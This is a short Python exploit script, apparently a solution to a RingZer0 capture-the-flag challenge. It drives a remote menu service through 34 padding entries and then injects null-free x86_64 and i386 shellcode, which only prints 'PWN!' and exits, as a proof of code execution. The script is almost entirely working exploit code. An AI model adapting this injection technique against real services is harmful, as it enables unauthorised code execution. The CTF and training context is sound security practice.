#!/usr/bin/env python3
import socket
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10235

# x86_64 Linux, no null/newline bytes: write(1, "PWN!", 4); exit(0)
SC64 = (
    b"\x6a\x01\x58\x6a\x01\x5f\x68\x50\x57\x4e\x21\x48\x89\xe6"
    b"\x6a\x04\x5a\x0f\x05\x6a\x3c\x58\x31\xff\x0f\x05"
)

# i386 Linux, no null/newline bytes: write(1, "PWN!", 4); exit(0)
SC32 = (
    b"\x31\xc0\xb0\x04\x31\xdb\x43\x68\x50\x57\x4e\x21\x89\xe1\xb2\x04\xcd\x80"
    b"\x31\xc0\xb0\x01\x31\xdb\xcd\x80"
)


def recv_some(sock, seconds=0.8):
    sock.setblocking(False)
    out = b""
    end = time.time() + seconds
    while time.time() < end:
        try:
            d = sock.recv(8192)
            if not d:
                break
            out += d
            end = time.time() + 0.2
        except BlockingIOError:
            time.sleep(0.01)
    sock.setblocking(True)
    return out


def send(sock, data):
    sock.sendall(data if isinstance(data, bytes) else data.encode())
    time.sleep(0.02)


def run(sc, label):
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        recv_some(s, 1.0)
        for i in range(1, 35):
            send(s, "3\n")
            recv_some(s, 0.2)
            send(s, f"{i}\n")
            recv_some(s, 0.2)
            send(s, b"PAD\n")
            recv_some(s, 0.35)
        send(s, "3\n")
        recv_some(s, 0.3)
        send(s, "35\n")
        recv_some(s, 0.3)
        send(s, sc + b"\n")
        data = recv_some(s, 2.0)
        print(f"===== {label} =====")
        print(data.decode("latin1", "replace"))


run(SC64, "x86_64")
run(SC32, "i386")
